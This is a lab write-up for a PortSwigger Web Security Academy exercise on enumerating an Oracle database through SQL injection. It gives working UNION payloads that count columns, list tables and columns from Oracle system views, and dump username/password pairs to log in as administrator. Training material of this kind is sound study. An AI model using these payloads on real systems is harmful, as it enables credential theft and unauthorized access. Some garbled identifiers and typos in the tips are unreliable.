---
title: "Oracle Database Enumeration | PortSwigger"
description: >-
  Oracle Database Enumeration notes for PortSwigger Web Security Academy labs, including exploitation workflow, payload testing, Burp Suite validation, and remediation context.
icon: database
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---
# Oracle Database Enumeration

### SQL Injection Attack, Listing the Database Contents on Oracle

{% embed URL="https://portswigger.net/web-security/SQL-injection/examining-the-database/lab-listing-database-contents-oracle" %}

* **Context / Vulnerability:** `category` filter vulnerable to SQL injection (results returned in response). Using `ORDER BY` / `UNION` allows enumeration of and extract data from Oracle system views.
* **Objective:** Identify the user table, list its columns, extract `username` / `password` pairs and connect as `administrator`.

### Concise Steps (payloads Provided)

1. **Determine the number of columns**/
Test `ORDER BY` incremental until error:

    ```sql
    ' ORDER BY 2-- -
    ' ORDER BY 3-- -
    ```
2. Validate UNION SELECT (same number of columns as the original request):

```sql
' UNION SELECT '1','2'-- -
```

3. **List tables (Oracle)** — use `ALL_TABLES`:

```sql
' UNION SELECT NULL, table_name FROM all_tables-- -
```

(Adapt `NULL`/number of columns according to the vulnerable query.)

4. List columns of an identified table (here USERS/ JREIFY):

```sql
' UNION SELECT NULL, column_name
  FROM all_tab_columns
  WHERE table_name = 'USERS_JREIFY'-- -
```

Note:  Oracle normalizes names not listed in MAJUSCULES.

5. Extract Content (dump) — example with columns identified:

```sql
' UNION SELECT USERNAME_SWTJLF, PASSWORD_NTBPBA
  FROM USERS_JREIFY-- -
```

Adjust order/types; use `TO_CHAR`, `CAST` or `NULL` to match types if necessary.

6. **Admin Login**

* Use the exfiled credentials on the login page.
* Or, if necessary, execute an authentication bypass once the columns have been confirmed.

Useful technical details

* If UNION fails due to different types, replace columns with null or TO/ CHAR(col) to force compatibility.
* Metadata exponent views (ALL/ TABLES, ALL/ TAB/ COLUMNS, DBA/ /*) may be restricted by DB account privileges; access varies according to the application rights.
* Oracle often requires names in MAJUSCULES for comparison table/ name = 'USERS/ JREIFY' unless the table was created between quotes.

Impact

* Identifier compatibility, increased access, data exfiltion/modification, complete application control.
